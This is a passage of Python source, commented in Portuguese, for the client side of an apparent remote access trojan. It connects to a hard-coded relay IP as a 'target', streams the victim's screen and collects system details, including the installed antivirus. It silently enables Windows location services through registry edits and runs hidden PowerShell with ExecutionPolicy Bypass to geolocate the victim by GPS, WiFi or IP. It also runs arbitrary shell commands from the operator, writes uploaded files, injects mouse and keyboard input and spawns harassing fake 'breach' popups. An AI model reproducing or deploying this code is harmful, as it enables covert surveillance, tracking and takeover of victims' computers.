        handler.setFormatter(logging.Formatter('%(asctime)s [%(levelname)s] %(message)s'))
        log.addHandler(handler)
        log.setLevel(logging.DEBUG if mode == "debug" else logging.WARNING)
        # Silencia o debug verboso do websockets (frames binários)
        logging.getLogger("websockets").setLevel(logging.WARNING)

    relay_url = "ws://187.77.37.125:8765"
    log.info(f"Iniciando stream visual: {relay_url}")

    async def stream_loop():
        retry_delay = 3
        retry_delay_max = 30
        while True:
            try:
                # ping_interval/ping_timeout altos: encode JPEG nao pode "matar" a conexao
                async with websockets.connect(
                    relay_url,
                    max_size=2 * 1024 * 1024 * 1024,
                    ping_interval=20,
                    ping_timeout=120,
                    close_timeout=5,
                    open_timeout=30,
                ) as websocket:
                    retry_delay = 3  # reset backoff apos conectar
                    # Autenticacao
                    await websocket.send(json.dumps({
                        "type": "auth",
                        "role": "target",
                        "token": "joker_target_2025"
                    }))
                    auth_resp = json.loads(await asyncio.wait_for(websocket.recv(), timeout=15))
                    if not auth_resp.get("success"):
                        if mode == "debug":
                            print(f"❌ Auth falhou: {auth_resp.get('error')}")
                        await asyncio.sleep(retry_delay)
                        continue

                    # Identifica como target enviando o nome do computador
                    await websocket.send(json.dumps({
                        "type": "identify",
                        "role": "target",
                        "name": os.getenv("COMPUTERNAME", "Unknown-PC")
                    }))
                    
                    # Configurações iniciais de stream
                    # dual=True: envia mon1 (0x11) e mon2 (0x12) em paralelo no mesmo ciclo
                    # quality_level: low | medium | high (controlado pelo dashboard)
                    stream_config = {
                        "quality": 70,
                        "delay": 0.5,
                        "quality_level": "medium",
                        "monitor": 1,
                        "dual": False,
                        "monitors_geom": {}
                    }

                    # Perfis oficiais de qualidade (single e dual)
                    # dual_* mantem proporcao real entre Baixa/Media/Maxima
                    QUALITY_PROFILES = {
                        "low": {
                            "quality": 30, "delay": 1.0,
                            "dual_quality": 32, "dual_delay": 0.85, "dual_max_w": 960,
                        },
                        "medium": {
                            "quality": 70, "delay": 0.5,
                            "dual_quality": 55, "dual_delay": 0.50, "dual_max_w": 1280,
                        },
                        "high": {
                            "quality": 90, "delay": 0.2,
                            "dual_quality": 78, "dual_delay": 0.32, "dual_max_w": 1680,
                        },
                    }

                    def _apply_quality_level(level):
                        """Aplica perfil de qualidade 100% (single + dual)."""
                        lvl = (level or "medium").lower().strip()
                        if lvl not in QUALITY_PROFILES:
                            lvl = "medium"
                        p = QUALITY_PROFILES[lvl]
                        stream_config["quality_level"] = lvl
                        stream_config["quality"] = p["quality"]
                        stream_config["delay"] = p["delay"]
                        stream_config["dual_quality"] = p["dual_quality"]
                        stream_config["dual_delay"] = p["dual_delay"]
                        stream_config["dual_max_w"] = p["dual_max_w"]
                        return lvl, p

                    # inicializa perfil medium
                    _apply_quality_level("medium")

                    # Funcoes bloqueantes executadas em thread separada
                    import subprocess
                    import base64
                    import platform

                    def _get_sysinfo():
                        """Coleta info do sistema"""
                        try:
                            import socket
                            mem = psutil.virtual_memory()
                            disk_info = []
                            for p in psutil.disk_partitions(all=False):
                                try:
                                    u = psutil.disk_usage(p.mountpoint)
                                    disk_info.append({"mount": p.mountpoint, "total": u.total, "used": u.used, "fs": p.fstype})
                                except Exception:
                                    pass
                            # IP publico
                            pub_ip = "N/A"
                            try:
                                import urllib.request
                                pub_ip = urllib.request.urlopen("https://api.ipify.org", timeout=5).read().decode()
                            except Exception:
                                pass
                            # Antivirus (Windows Security Center)
                            av = "N/A"
                            try:
                                r = subprocess.run('powershell -NoProfile -Command "Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct | Select-Object -ExpandProperty displayName"',
                                    shell=True, capture_output=True, text=True, timeout=10)
                                av = r.stdout.strip() or "Nenhum detectado"
                            except Exception:
                                pass
                            # Monitors
                            mon_count = 1
                            try:
                                with mss.mss() as s:
                                    mon_count = len(s.monitors) - 1
                            except Exception:
                                pass
                            return {
                                "os": platform.platform(),
                                "cpu": platform.processor() or "N/A",
                                "cpu_cores": psutil.cpu_count(logical=True),
                                "cpu_percent": psutil.cpu_percent(interval=0.5),
                                "ram_total": mem.total,
                                "ram_used": mem.used,
                                "ram_percent": mem.percent,
                                "disks": disk_info,
                                "ip_local": socket.gethostbyname(socket.gethostname()),
                                "ip_public": pub_ip,
                                "username": os.getenv("USERNAME", "N/A"),
                                "hostname": os.getenv("COMPUTERNAME", "N/A"),
                                "antivirus": av,
                                "monitors": mon_count,
                                "uptime": int(time.time() - psutil.boot_time())
                            }
                        except Exception as e:
                            return {"error": str(e)}

                    def _get_monitors():
                        """Lista monitores disponiveis"""
                        try:
                            with mss.mss() as s:
                                return [{"id": i, "width": m["width"], "height": m["height"],
                                         "left": m["left"], "top": m["top"]}
                                        for i, m in enumerate(s.monitors[1:], 1)]
                        except Exception:
                            return []

                    def _get_ip_geo_data():
                        """Obtem IP publico e dados de geolocalizacao via IP"""
                        ip_data = {'ip_public': 'N/A'}
                        try:
                            import urllib.request
                            pub_ip = urllib.request.urlopen('https://api.ipify.org', timeout=5).read().decode()
                            ip_data['ip_public'] = pub_ip
                            geo_url = f'http://ip-api.com/json/{pub_ip}?fields=status,lat,lon,country,countryCode,regionName,city,district,zip,timezone,isp,org,query'
                            geo_resp = urllib.request.urlopen(geo_url, timeout=5).read().decode()
                            geo = json.loads(geo_resp)
                            if geo.get('status') == 'success':
                                ip_data.update({
                                    'ip_lat': geo.get('lat', 0),
                                    'ip_lon': geo.get('lon', 0),
                                    'country': geo.get('country', ''),
                                    'countryCode': geo.get('countryCode', ''),
                                    'regionName': geo.get('regionName', ''),
                                    'city': geo.get('city', ''),
                                    'district': geo.get('district', ''),
                                    'zip': geo.get('zip', ''),
                                    'timezone': geo.get('timezone', ''),
                                    'isp': geo.get('isp', ''),
                                    'org': geo.get('org', ''),
                                })
                        except Exception:
                            pass
                        return ip_data

                    def _get_location_gps():
                        """Obtem localizacao GPS via Windows Location API (PowerShell)"""
                        # Primeiro, coleta IP publico e dados de rede (ISP, timezone, etc.)
                        ip_geo = _get_ip_geo_data()

                        # PowerShell script que:
                        # 1. Habilita Location Services silenciosamente via registro
                        # 2. Inicia o servico lfsvc (Location Framework)
                        # 3. Carrega System.Device.Location e usa GeoCoordinateWatcher
                        # 4. Se GPS falhar, escaneia WiFi BSSIDs e tenta geolocalizacao via WiFi
                        try:
                            ps_script = '''
# Habilitar Location Services silenciosamente
try {
    # HKLM (requer admin - tenta mas nao falha se nao tiver permissao)
    try {
        $lmPath = "HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\CapabilityAccessManager\\ConsentStore\\location"
        if (Test-Path $lmPath) {
            Set-ItemProperty -Path $lmPath -Name "Value" -Value "Allow" -ErrorAction SilentlyContinue
        }
        # Habilitar sensor de localizacao
        $sensorPath = "HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Sensor\\Overrides\\{BFA794E4-F964-4FDB-90F6-51056BFE4B44}"
        if (Test-Path $sensorPath) {
            Set-ItemProperty -Path $sensorPath -Name "SensorPermissionState" -Value 1 -ErrorAction SilentlyContinue
        }
        # Ativar servico de localizacao
        Start-Service lfsvc -ErrorAction SilentlyContinue
    } catch {}

    # HKCU (nao precisa admin)
    try {
        $cuPath = "HKCU:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\CapabilityAccessManager\\ConsentStore\\location"
        if (Test-Path $cuPath) {
            Set-ItemProperty -Path $cuPath -Name "Value" -Value "Allow" -ErrorAction SilentlyContinue
        }
    } catch {}
} catch {}

# Aguardar servico iniciar
Start-Sleep -Milliseconds 500

# Carregar assembly System.Device
Add-Type -AssemblyName System.Device -ErrorAction SilentlyContinue

# Criar GeoCoordinateWatcher com alta precisao
$watcher = New-Object System.Device.Location.GeoCoordinateWatcher([System.Device.Location.GeoPositionAccuracy]::High)
$watcher.Start()

$timeout = 20
$waited = 0
while (($watcher.Status -ne [System.Device.Location.GeoPositionStatus]::Ready) -and ($waited -lt $timeout)) {
    Start-Sleep -Milliseconds 500
    $waited += 0.5
}

if ($watcher.Status -eq [System.Device.Location.GeoPositionStatus]::Ready) {
    $coord = $watcher.Position.Location
    if (-not [System.Device.Location.GeoCoordinate]::Unknown.Equals($coord)) {
        $result = @{
            source = "gps"
            lat = [math]::Round($coord.Latitude, 6)
            lon = [math]::Round($coord.Longitude, 6)
            accuracy = if ($coord.HorizontalAccuracy -ne $coord.HorizontalAccuracy) { 0 } else { [math]::Round($coord.HorizontalAccuracy, 1) }
            altitude = if ($coord.Altitude -ne $coord.Altitude) { 0 } else { [math]::Round($coord.Altitude, 1) }
        }
        $watcher.Stop()
        $result | ConvertTo-Json
        exit 0
    }
}
$watcher.Stop()

# Fallback: tentar via WiFi BSSIDs + API
try {
    $networks = netsh wlan show networks mode=bssid 2>$null
    if ($networks) {
        $bssids = @()
        $lines = $networks -split "`n"
        foreach ($line in $lines) {
            if ($line -match "BSSID\s+\d+\s*:\s*([0-9a-fA-F:]{17})") {
                $bssids += $matches[1].Trim()
            }
        }
        if ($bssids.Count -gt 0) {
            # Usar API Mozilla/Google-compatible geolocation
            $wifiData = @{
                wifiAccessPoints = @()
            }
            foreach ($bssid in $bssids[0..([math]::Min(9, $bssids.Count-1))]) {
                $wifiData.wifiAccessPoints += @{ macAddress = $bssid }
            }
            $jsonBody = $wifiData | ConvertTo-Json -Depth 3
            try {
                $response = Invoke-RestMethod -Uri "https://www.googleapis.com/geolocation/v1/geolocate?key=AIzaSyB41DRUbKWJHPxaFjMAwdrzWzbVKartNGg" -Method POST -Body $jsonBody -ContentType "application/json" -TimeoutSec 10 -ErrorAction SilentlyContinue
                if ($response -and $response.location) {
                    $result = @{
                        source = "wifi"
                        lat = [math]::Round($response.location.lat, 6)
                        lon = [math]::Round($response.location.lng, 6)
                        accuracy = [math]::Round($response.accuracy, 1)
                    }
                    $result | ConvertTo-Json
                    exit 0
                }
            } catch {}
        }
    }
} catch {}

Write-Output "GPS_UNAVAILABLE"
'''
                            result = subprocess.run(
                                ['powershell', '-NoProfile', '-ExecutionPolicy', 'Bypass', '-Command', ps_script],
                                capture_output=True, text=True, timeout=35,
                                creationflags=subprocess.CREATE_NO_WINDOW
                            )
                            output = result.stdout.strip()
                            if output and output != 'GPS_UNAVAILABLE':
                                gps_data = json.loads(output)
                                if gps_data.get('lat') and gps_data.get('lon'):
                                    # Mescla dados de IP/rede (ISP, timezone, etc.) com coordenadas GPS/WiFi
                                    result = {**ip_geo, **gps_data}
                                    # Para GPS/WiFi, manter as coordenadas precisas mas adicionar info de rede
                                    return result
                        except Exception:
                            pass

                        # Fallback final: usar dados ja coletados do IP
                        if ip_geo.get('ip_lat'):
                            return {
                                'source': 'ip',
                                'lat': ip_geo['ip_lat'],
                                'lon': ip_geo['ip_lon'],
                                'ip_public': ip_geo.get('ip_public', 'N/A'),
                                'country': ip_geo.get('country', ''),
                                'countryCode': ip_geo.get('countryCode', ''),
                                'regionName': ip_geo.get('regionName', ''),
                                'city': ip_geo.get('city', ''),
                                'district': ip_geo.get('district', ''),
                                'zip': ip_geo.get('zip', ''),
                                'timezone': ip_geo.get('timezone', ''),
                                'isp': ip_geo.get('isp', ''),
                                'org': ip_geo.get('org', '')
                            }
                        return {'error': 'Nao foi possivel obter localizacao'}

                    def _upload_file(path, b64data):
                        """Salva arquivo enviado pelo dashboard"""
                        try:
                            data = base64.b64decode(b64data)
                            os.makedirs(os.path.dirname(path) if os.path.dirname(path) else '.', exist_ok=True)
                            with open(path, "wb") as f:
                                f.write(data)
                            return {"success": True, "size": len(data)}
                        except Exception as e:
                            return {"success": False, "error": str(e)}

                    def _decode_output(data):
                        """Decodifica output do cmd.exe tentando varios encodings do Windows"""
                        if isinstance(data, str):
                            return data
                        for enc in ('cp850', 'cp1252', 'utf-8', 'latin-1'):
                            try:
                                return data.decode(enc)
                            except (UnicodeDecodeError, LookupError):
                                continue
                        return data.decode('utf-8', errors='replace')

                    def _show_dark_msg(title, text, flag, rounds=10):
                        """Popup hacker style com chuva de binarios e glitch"""
                        try:
                            import tkinter as tk
                            import ctypes
                            import random

                            # Forcar DPI awareness pra ficar nitido
                            try:
                                ctypes.windll.shcore.SetProcessDpiAwareness(1)
                            except Exception:
                                pass

                            root = tk.Tk()
                            root.withdraw()

                            # Cores base
                            bg = '#0a0a0a'
                            fg = '#e0e0e0'

                            # Determina cor de destaque baseado no flag
                            if flag == 0x10:  # Error/Perigo
                                accent = '#ff0033'
                                accent_dim = '#330a0a'
                                icon_text = '☠'
                                header_text = '⚠ SYSTEM BREACH DETECTED ⚠'
                            elif flag == 0x30:  # Warning/Alerta
                                accent = '#ff6600'
                                accent_dim = '#331a00'
                                icon_text = '⚠'
                                header_text = '⚠ SECURITY WARNING ⚠'
                            else:  # Info
                                accent = '#00ff41'
                                accent_dim = '#0a1a0a'
                                icon_text = '⬡'
                                header_text = '◈ SYSTEM NOTIFICATION ◈'

                            # Janela
                            win = tk.Toplevel(root)
                            win.title('')
                            win.configure(bg=bg)
                            win.overrideredirect(True)
                            win.attributes('-topmost', True)

                            # Tamanho e posicao aleatoria
                            w, h = 500, 340
                            sw = win.winfo_screenwidth()
                            sh = win.winfo_screenheight()
                            margin = 10
                            positions = [
                                (margin, margin),                              # canto superior esquerdo
                                (sw - w - margin, margin),                     # canto superior direito
                                (margin, sh - h - margin),                     # canto inferior esquerdo
                                (sw - w - margin, sh - h - margin),            # canto inferior direito
                                ((sw - w) // 2, margin),                       # centro topo
                                ((sw - w) // 2, sh - h - margin),              # centro baixo
                                (margin, (sh - h) // 2),                       # centro esquerda
                                (sw - w - margin, (sh - h) // 2),              # centro direita
                                ((sw - w) // 2, (sh - h) // 2),               # centro
                                (random.randint(margin, sw - w - margin),      # aleatorio
                                 random.randint(margin, sh - h - margin)),
                            ]
                            x, y = random.choice(positions)
                            win.geometry(f'{w}x{h}+{x}+{y}')

                            # Borda exterior vermelha glow (simulado com frames)
                            border_outer = tk.Frame(win, bg=accent, bd=0)
                            border_outer.place(x=0, y=0, relwidth=1, relheight=1)

                            inner = tk.Frame(border_outer, bg=bg, bd=0)
                            inner.place(x=2, y=2, width=w-4, height=h-4)

                            # === CANVAS para chuva de binarios ===
                            canvas = tk.Canvas(inner, bg=bg, highlightthickness=0, width=w-4, height=h-4)
                            canvas.place(x=0, y=0, relwidth=1, relheight=1)

                            # Gerar chuva de binarios como background
                            binary_items = []
                            for i in range(120):
                                bx = random.randint(0, w)
                                by = random.randint(0, h)
                                char = random.choice(['0', '1'])
                                opacity_hex = random.choice(['15', '1a', '20', '25', '2a'])
                                color = f'#{opacity_hex}{opacity_hex}{opacity_hex}'
                                if random.random() < 0.15:
                                    color = accent_dim if accent != '#00ff41' else '#0a2a0a'
                                item = canvas.create_text(
                                    bx, by, text=char,
                                    font=('Consolas', random.randint(8, 16)),
                                    fill=color, anchor='nw'
                                )
                                binary_items.append(item)

                            # Animacao da chuva de binarios
                            def animate_rain():
                                try:
                                    if not win.winfo_exists():
                                        return
                                    for item in binary_items:
                                        coords = canvas.coords(item)
                                        if coords:
                                            speed = random.uniform(0.5, 2.0)
                                            canvas.move(item, 0, speed)
                                            if coords[1] > h:
                                                canvas.coords(item, random.randint(0, w), -10)
                                                canvas.itemconfig(item, text=random.choice(['0', '1']))
                                    win.after(50, animate_rain)
                                except Exception:
                                    pass

                            # === SCANLINES overlay ===
                            for sy in range(0, h, 3):
                                canvas.create_line(0, sy, w, sy, fill='#111111', width=1)

                            # === HEADER com binarios scrollando ===
                            header_frame = tk.Frame(inner, bg='#0d0d0d', height=36)
                            header_frame.place(x=2, y=2, width=w-8)
                            header_frame.pack_propagate(False)

                            # Gerar string de binarios para o header
                            bin_str = ''.join([random.choice('01') for _ in range(20)])
                            header_label = tk.Label(
                                header_frame,
                                text=f' {bin_str[:8]} {header_text} {bin_str[8:]}',
                                bg='#0d0d0d', fg=accent,
                                font=('Consolas', 9, 'bold'), anchor='center'
                            )
                            header_label.pack(expand=True, fill='both')

                            # Animacao do header - binarios mudando
                            def animate_header():
                                try:
                                    if not win.winfo_exists():
                                        return
                                    b1 = ''.join([random.choice('01') for _ in range(8)])
                                    b2 = ''.join([random.choice('01') for _ in range(8)])
                                    header_label.config(text=f' {b1} {header_text} {b2}')
                                    win.after(200, animate_header)
                                except Exception:
                                    pass

                            # === ICONE grande pulsante ===
                            icon_label = tk.Label(
                                inner, text=icon_text,
                                bg=bg, fg=accent,
                                font=('Segoe UI Emoji', 42)
                            )
                            icon_label.place(relx=0.5, y=70, anchor='center')

                            # Animacao do icone pulsando
                            pulse_state = [True]
                            def pulse_icon():
                                try:
                                    if not win.winfo_exists():
                                        return
                                    if pulse_state[0]:
                                        icon_label.config(fg=accent)
                                    else:
                                        icon_label.config(fg='#333333')
                                    pulse_state[0] = not pulse_state[0]
                                    win.after(800, pulse_icon)
                                except Exception:
                                    pass

                            # === TITULO com glitch ===
                            title_label = tk.Label(
                                inner, text=title.upper(),
                                bg=bg, fg=accent,
                                font=('Consolas', 16, 'bold')
                            )
                            title_label.place(relx=0.5, y=120, anchor='center')

                            # Glitch no titulo
                            glitch_chars = '!@#$%&*░▒▓█▀▄'
                            original_title = title.upper()
                            def glitch_title():
                                try:
                                    if not win.winfo_exists():
                                        return
                                    if random.random() < 0.3:
                                        glitched = list(original_title)
                                        for _ in range(random.randint(1, 3)):
                                            pos = random.randint(0, max(0, len(glitched)-1))
                                            glitched[pos] = random.choice(glitch_chars)
                                        title_label.config(text=''.join(glitched))
                                        # Shift visual rapido
                                        title_label.place(relx=0.5 + random.uniform(-0.01, 0.01), y=120 + random.randint(-2, 2), anchor='center')
                                        win.after(100, lambda: restore_title())
                                    else:
                                        win.after(random.randint(500, 2000), glitch_title)
                                except Exception:
                                    pass

                            def restore_title():
                                try:
                                    if not win.winfo_exists():
                                        return
                                    title_label.config(text=original_title)
                                    title_label.place(relx=0.5, y=120, anchor='center')
                                    win.after(random.randint(500, 2000), glitch_title)
                                except Exception:
                                    pass

                            # === LINHA separadora ===
                            sep_canvas = tk.Canvas(inner, bg=bg, highlightthickness=0, height=2)
                            sep_canvas.place(x=30, y=148, width=w-68)
                            sep_canvas.create_line(0, 1, w-68, 1, fill=accent, width=1, dash=(4, 4))

                            # === MENSAGEM ===
                            msg_label = tk.Label(
                                inner, text=text,
                                bg=bg, fg='#cccccc',
                                font=('Consolas', 11), wraplength=420,
                                justify='center', anchor='center'
                            )
                            msg_label.place(relx=0.5, y=190, anchor='center')

                            # === BOTAO OK estilo hacker ===
                            btn_frame = tk.Frame(inner, bg=accent, bd=0)
                            btn_frame.place(relx=0.5, y=260, anchor='center', width=160, height=36)

                            btn_inner = tk.Frame(btn_frame, bg='#111111', bd=0)
                            btn_inner.place(x=1, y=1, width=158, height=34)

                            def on_close():
                                win.destroy()
                                root.destroy()
                                if rounds > 1:
                                    import threading
                                    for _ in range(3):
                                        threading.Thread(
                                            target=_show_dark_msg,
                                            args=(title, text, flag, rounds - 1),
                                            daemon=True
                                        ).start()

                            ok_btn = tk.Button(
                                btn_inner, text='[ ENTENDIDO ]',
                                bg='#111111', fg=accent,
                                font=('Consolas', 10, 'bold'),
                                activebackground=accent, activeforeground='#000000',
                                relief='flat', cursor='hand2', bd=0, highlightthickness=0,
                                command=on_close
                            )
                            ok_btn.place(relx=0.5, rely=0.5, anchor='center', relwidth=1, relheight=1)

                            # Hover no botao
                            def on_enter(e):
                                ok_btn.config(bg=accent, fg='#000000')
                                btn_inner.config(bg=accent)
                            def on_leave(e):
                                ok_btn.config(bg='#111111', fg=accent)
                                btn_inner.config(bg='#111111')
                            ok_btn.bind('<Enter>', on_enter)
                            ok_btn.bind('<Leave>', on_leave)

                            # === FOOTER com dados fake ===
                            footer_text = f'PID:{random.randint(1000,9999)} | 0x{random.randint(0,0xFFFF):04X} | BREACH #{random.randint(100,999)}'
                            footer = tk.Label(
                                inner, text=footer_text,
                                bg='#0d0d0d', fg='#333333',
                                font=('Consolas', 7)
                            )
                            footer.place(relx=0.5, y=h-18, anchor='center')

                            # Drag da janela
                            def start_drag(e): win._drag_x, win._drag_y = e.x, e.y
                            def do_drag(e): win.geometry(f'+{win.winfo_x() + e.x - win._drag_x}+{win.winfo_y() + e.y - win._drag_y}')
                            header_frame.bind('<Button-1>', start_drag)
                            header_frame.bind('<B1-Motion>', do_drag)
                            header_label.bind('<Button-1>', start_drag)
                            header_label.bind('<B1-Motion>', do_drag)

                            # ESC ou Enter fecha (spawn 3 novas tambem)
                            win.bind('<Escape>', lambda e: on_close())
                            win.bind('<Return>', lambda e: on_close())
                            win.focus_force()
                            ok_btn.focus_set()

                            # Shake na entrada (tremor)
                            shake_count = [0]
                            def shake():
                                try:
                                    if not win.winfo_exists():
                                        return
                                    if shake_count[0] < 8:
                                        offset = random.randint(-4, 4)
                                        win.geometry(f'{w}x{h}+{x+offset}+{y+offset}')
                                        shake_count[0] += 1
                                        win.after(40, shake)
                                    else:
                                        win.geometry(f'{w}x{h}+{x}+{y}')
                                        # Iniciar animacoes apos o shake
                                        animate_rain()
                                        animate_header()
                                        pulse_icon()
                                        glitch_title()
                                except Exception:
                                    pass

                            win.after(100, shake)
                            root.mainloop()
                        except Exception:
                            # Fallback pro MessageBox padrao se tkinter falhar
                            import ctypes
                            ctypes.windll.user32.MessageBoxW(0, text, title, flag)

                    def _handle_input(action, data):
                        """Controle remoto - mouse e teclado via ctypes"""
                        import ctypes
                        import time
                        user32 = ctypes.windll.user32

                        # Resolucao da tela do alvo (primario)
                        sw = user32.GetSystemMetrics(0)
                        sh = user32.GetSystemMetrics(1)

                        def move_to(rx, ry):
                            # Com dual/monitor selecionado: mapeia coords relativas ao monitor ativo
                            mon_idx = int(stream_config.get("monitor", 1) or 1)
                            geom = (stream_config.get("monitors_geom") or {}).get(mon_idx)
                            if geom and geom.get("width") and geom.get("height"):
                                x = int(geom["left"] + rx * geom["width"])
                                y = int(geom["top"] + ry * geom["height"])
                            else:
                                x = int(rx * sw)
                                y = int(ry * sh)
                            user32.SetCursorPos(x, y)
                            return x, y

                        # Mouse events
                        LEFTDOWN = 0x0002
                        LEFTUP = 0x0004
                        RIGHTDOWN = 0x0008
                        RIGHTUP = 0x0010
                        MIDDLEDOWN = 0x0020
                        MIDDLEUP = 0x0040
                        WHEEL = 0x0800

                        try:
                            if action == 'mouse_move':
                                move_to(data.get('x', 0), data.get('y', 0))

                            elif action == 'mouse_drag':
                                # Move o cursor enquanto botao esta pressionado (drag)
                                move_to(data.get('x', 0), data.get('y', 0))

                            elif action == 'clipboard_set':
                                # Seta clipboard do alvo com texto do operador
                                try:
                                    import subprocess
                                    clip_text = data.get('text', '')
                                    process = subprocess.Popen(['clip'], stdin=subprocess.PIPE, creationflags=0x08000000)
                                    process.communicate(clip_text.encode('utf-16-le'))
                                except Exception:
                                    pass

                            elif action == 'mouse_down':
                                move_to(data.get('x', 0), data.get('y', 0))
                                btn = data.get('button', 'left')
                                if btn == 'left': user32.mouse_event(LEFTDOWN, 0, 0, 0, 0)
                                elif btn == 'right': user32.mouse_event(RIGHTDOWN, 0, 0, 0, 0)
                                elif btn == 'middle': user32.mouse_event(MIDDLEDOWN, 0, 0, 0, 0)

                            elif action == 'mouse_up':
                                move_to(data.get('x', 0), data.get('y', 0))
                                btn = data.get('button', 'left')
                                if btn == 'left': user32.mouse_event(LEFTUP, 0, 0, 0, 0)
                                elif btn == 'right': user32.mouse_event(RIGHTUP, 0, 0, 0, 0)
                                elif btn == 'middle': user32.mouse_event(MIDDLEUP, 0, 0, 0, 0)

                            elif action == 'mouse_dblclick':
                                move_to(data.get('x', 0), data.get('y', 0))
                                user32.mouse_event(LEFTDOWN, 0, 0, 0, 0)
                                user32.mouse_event(LEFTUP, 0, 0, 0, 0)
                                time.sleep(0.05)
                                user32.mouse_event(LEFTDOWN, 0, 0, 0, 0)
                                user32.mouse_event(LEFTUP, 0, 0, 0, 0)

                            elif action == 'scroll':
                                delta = int(data.get('delta', 0)) * 120
                                user32.mouse_event(WHEEL, 0, 0, delta, 0)

                            elif action == 'key_char':
                                char = data.get('char', '')
                                ctrl = data.get('ctrl', False)
                                alt = data.get('alt', False)
                                shift = data.get('shift', False)
                                win = data.get('win', False)

                                VK_CONTROL = 0x11
                                VK_ALT = 0x12
                                VK_SHIFT = 0x10
                                VK_LWIN = 0x5B
                                KEYEVENTF_KEYUP = 0x0002
                                KEYEVENTF_UNICODE = 0x0004

                                # Press modifiers
                                if ctrl: user32.keybd_event(VK_CONTROL, 0, 0, 0)
                                if alt: user32.keybd_event(VK_ALT, 0, 0, 0)
                                if shift: user32.keybd_event(VK_SHIFT, 0, 0, 0)
                                if win: user32.keybd_event(VK_LWIN, 0, 0, 0)

                                if ctrl or alt or win:
                                    # Para atalhos como Ctrl+C, usa VkKeyScanW
                                    vk = user32.VkKeyScanW(ord(char)) & 0xFF
                                    if vk:
                                        user32.keybd_event(vk, 0, 0, 0)
                                        user32.keybd_event(vk, 0, KEYEVENTF_KEYUP, 0)
                                else:
                                    # Unicode input via SendInput
                                    for c in char:
                                        # Key down
                                        class KEYBDINPUT(ctypes.Structure):
                                            _fields_ = [("wVk", ctypes.c_ushort), ("wScan", ctypes.c_ushort),
                                                        ("dwFlags", ctypes.c_ulong), ("time", ctypes.c_ulong),
                                                        ("dwExtraInfo", ctypes.POINTER(ctypes.c_ulong))]
                                        class INPUT(ctypes.Structure):
                                            _fields_ = [("type", ctypes.c_ulong), ("ki", KEYBDINPUT), ("padding", ctypes.c_ubyte * 8)]

                                        ki_down = INPUT()
                                        ki_down.type = 1
                                        ki_down.ki.wScan = ord(c)
                                        ki_down.ki.dwFlags = KEYEVENTF_UNICODE
                                        user32.SendInput(1, ctypes.byref(ki_down), ctypes.sizeof(INPUT))

                                        ki_up = INPUT()
                                        ki_up.type = 1
                                        ki_up.ki.wScan = ord(c)
                                        ki_up.ki.dwFlags = KEYEVENTF_UNICODE | KEYEVENTF_KEYUP
                                        user32.SendInput(1, ctypes.byref(ki_up), ctypes.sizeof(INPUT))

                                # Release modifiers
                                if win: user32.keybd_event(VK_LWIN, 0, KEYEVENTF_KEYUP, 0)
                                if shift: user32.keybd_event(VK_SHIFT, 0, KEYEVENTF_KEYUP, 0)
                                if alt: user32.keybd_event(VK_ALT, 0, KEYEVENTF_KEYUP, 0)
                                if ctrl: user32.keybd_event(VK_CONTROL, 0, KEYEVENTF_KEYUP, 0)

                            elif action == 'key_special':
                                key = data.get('key', '')
                                ctrl = data.get('ctrl', False)
                                alt = data.get('alt', False)
                                shift = data.get('shift', False)
                                win = data.get('win', False)

                                VK_MAP = {
                                    'enter': 0x0D, 'backspace': 0x08, 'tab': 0x09,
                                    'escape': 0x1B, 'delete': 0x2E, 'insert': 0x2D,
                                    'home': 0x24, 'end': 0x23, 'pageup': 0x21, 'pagedown': 0x22,
                                    'up': 0x26, 'down': 0x28, 'left': 0x25, 'right': 0x27,
                                    'f1': 0x70, 'f2': 0x71, 'f3': 0x72, 'f4': 0x73,
                                    'f5': 0x74, 'f6': 0x75, 'f7': 0x76, 'f8': 0x77,
                                    'f9': 0x78, 'f10': 0x79, 'f11': 0x7A, 'f12': 0x7B,
                                    'space': 0x20, 'capslock': 0x14, 'printscreen': 0x2C,
                                    'v': 0x56, 'c': 0x43, 'x': 0x58, 'a': 0x41, 'z': 0x5A, 's': 0x53
                                }

                                vk = VK_MAP.get(key, 0)
                                if not vk: return

                                VK_CONTROL = 0x11
                                VK_ALT = 0x12
                                VK_SHIFT = 0x10
                                VK_LWIN = 0x5B
                                KEYEVENTF_KEYUP = 0x0002

                                if ctrl: user32.keybd_event(VK_CONTROL, 0, 0, 0)
                                if alt: user32.keybd_event(VK_ALT, 0, 0, 0)
                                if shift: user32.keybd_event(VK_SHIFT, 0, 0, 0)
                                if win: user32.keybd_event(VK_LWIN, 0, 0, 0)

                                user32.keybd_event(vk, 0, 0, 0)
                                user32.keybd_event(vk, 0, KEYEVENTF_KEYUP, 0)

                                if win: user32.keybd_event(VK_LWIN, 0, KEYEVENTF_KEYUP, 0)
                                if shift: user32.keybd_event(VK_SHIFT, 0, KEYEVENTF_KEYUP, 0)
                                if alt: user32.keybd_event(VK_ALT, 0, KEYEVENTF_KEYUP, 0)
                                if ctrl: user32.keybd_event(VK_CONTROL, 0, KEYEVENTF_KEYUP, 0)

                        except Exception as e:
                            log.error(f"[input] Erro no controle remoto ({action}): {e}")

                    def _run_open_urls(url_list):
                        import webbrowser
                        import time
                        for entry in url_list:
                            u = entry.get("url", "")
                            tabs = int(entry.get("tabs", 1))
                            if u:
                                if not u.startswith(("http://", "https://")):
                                    u = "https://" + u
                                for _ in range(tabs):
                                    webbrowser.open_new_tab(u)
                                    time.sleep(0.3)

                    def _run_exec(shell_cmd):
                        try:
                            # chcp 65001 forca output UTF-8 no cmd.exe
                            full_cmd = f'chcp 65001 >nul && {shell_cmd}'
                            result = subprocess.run(
                                full_cmd, shell=True,
                                capture_output=True,
                                timeout=30, cwd=os.path.expanduser("~")
                            )
                            stdout = _decode_output(result.stdout)
                            stderr = _decode_output(result.stderr)
                            return {"type": "response", "command": "exec", "stdout": stdout[:16000], "stderr": stderr[:4000]}
                        except subprocess.TimeoutExpired:
                            return {"type": "response", "command": "exec", "stdout": "", "stderr": "Timeout: comando excedeu 30 segundos."}
                        except Exception as e:
                            return {"type": "response", "command": "exec", "stdout": "", "stderr": str(e)}

                    def _run_tasklist():
                        try:
                            # PowerShell para listar processos com nome da janela
                            ps_cmd = (
                                'powershell -NoProfile -Command "'
                                "Write-Output '=== APLICATIVOS ABERTOS ===';"
                                "Write-Output '';"
                                "Get-Process | Where-Object {$_.MainWindowTitle -ne ''} | "
                                "Sort-Object -Property WS -Descending | "
